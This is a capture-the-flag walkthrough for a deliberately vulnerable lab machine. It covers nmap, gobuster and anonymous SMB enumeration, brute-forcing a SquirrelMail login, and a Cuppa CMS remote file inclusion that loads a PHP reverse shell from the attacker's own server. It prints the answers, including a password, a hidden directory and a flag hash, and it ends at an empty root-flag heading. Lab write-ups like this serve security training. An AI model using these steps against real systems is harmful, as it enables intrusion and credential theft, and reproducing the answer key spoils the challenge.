# Deploy and compromise the vulnerable machine!
## What is Miles password for his emails?
Run `nmap -A -p- IP` to check all ports of the machine. You will see that the samba-ports of the target are open. Continue the recon part of the task by running `gobuster dir --url http://IP -w /path/to/wordlist.txt -t 64`. By checking the returned directories you will find that only the "squirrelmail"-directory is accessible and that we require credentials to login. To find the credentials you can check the samba-ports. Run `smbclient -L \\\\IP` and enter nothing as password. You will find an anonymous-share. Run `smbclient -L \\\\IP\\anonymous` and you get access to the share. Check the files in the share and in the log-directory. The "log1.txt"-file contains a list of random words. Going to the squirrelmail-directory on the server we can use this list as a password-list. By doing so we get the password of milesdyson. 

**cyborg007haloterminator**

## What is the hidden directory?
Check the mails of milesdyson and you will find a mail containing a reset password. With this information we can log-in to miles smb-share by running `smbclient -U milesdyson //IP/milesdyson`. After logging in to the share you can search through the share and you will find a single txt-file called "important.txt". In this file we will find the mention of a single directory.

**/45kra24zxs28v3yd**

## What is the vulnerability called when you can include a remote file for malicious purposes?
**Remote File Inclusion**

## What is the user flag?
Go to the newly found directory. From there run gobuster to check for more directories. You will find an "administrator"-login that uses "Cuppa CMS". Search "Cuppa CMS" in exploit-db and you will find an exploit. To use the exploit you can enter "http://IP/45kra24zxs28v3yd/administrator/alerts/alertConfigField.php?urlConfig=PARAMETER". Instead of "PARAMETER" we can enter directories or urls. Download a php-reverse-shell. Start the listener on your device. Start a server on your device and enter "http://YOUR_IP:PORT/shell.php" instead of the PARAMETER to start the shell. Once the shell is established run `cat /home/milesdyson/user.txt` and get the flag.

**7ce5c2109a40f958099283600a9ae807**

## What is the root flag?